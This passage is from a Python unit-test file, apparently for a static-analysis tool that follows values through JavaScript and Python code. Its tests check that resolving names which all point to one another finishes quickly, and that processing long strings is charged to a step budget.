            jh_values._swept, jh_values._taken_apart = real, apart
        return kept[0]

    def test_names_that_lead_to_each_other(self):
        import ast
        import jh_jsparse
        names = ["a%d" % i for i in range(30)]
        rows = [(one, "%s.x" % other) for one in names for other in names if one != other]
        script = self.swept(lambda text: jh_values.in_script(text, False), "var %s;\n" % ", ".join(names) + "".join(
            "function f%d() { %s = %s; }\n" % (k, *row) for k, row in enumerate(rows)) + "function g() { a0.b(1); }\n")
        python = self.swept(jh_values.in_python, " = ".join(names) + " = q()\n" + "".join(
            "def f%d():\n    global %s\n    %s = %s\n" % (k, row[0], *row) for k, row in enumerate(rows)) + "def g():\n    a0.b(1)\n")
        for sweep, asked in ((script, [one.callee for one in jh_jsparse.walk(script.tree) if one.kind == "CallExpression"][-1]),
                             (python, [one.func for one in ast.walk(python.tree) if isinstance(one, ast.Call)][-1])):
            sweep.paths_at = {}
            began = time.process_time()
            self.assertIsNone(sweep.library_path(asked))
            self.assertLess(time.process_time() - began, 1)

    def test_to_look_at_a_long_text_is_paid_for(self):
        s = self.swept(jh_values.in_python, "a = b(1)\n").s
        at = s.slot()
        s.learn(at, jh_values.ANY)
        before = s.steps
        for i in range(100):
            s.learn(at, ("s", "%d " % i + "abc def " * 400))
        self.assertGreater(s.steps - before, 100 * 3200 // 10)


if __name__ == "__main__":
    unittest.main()
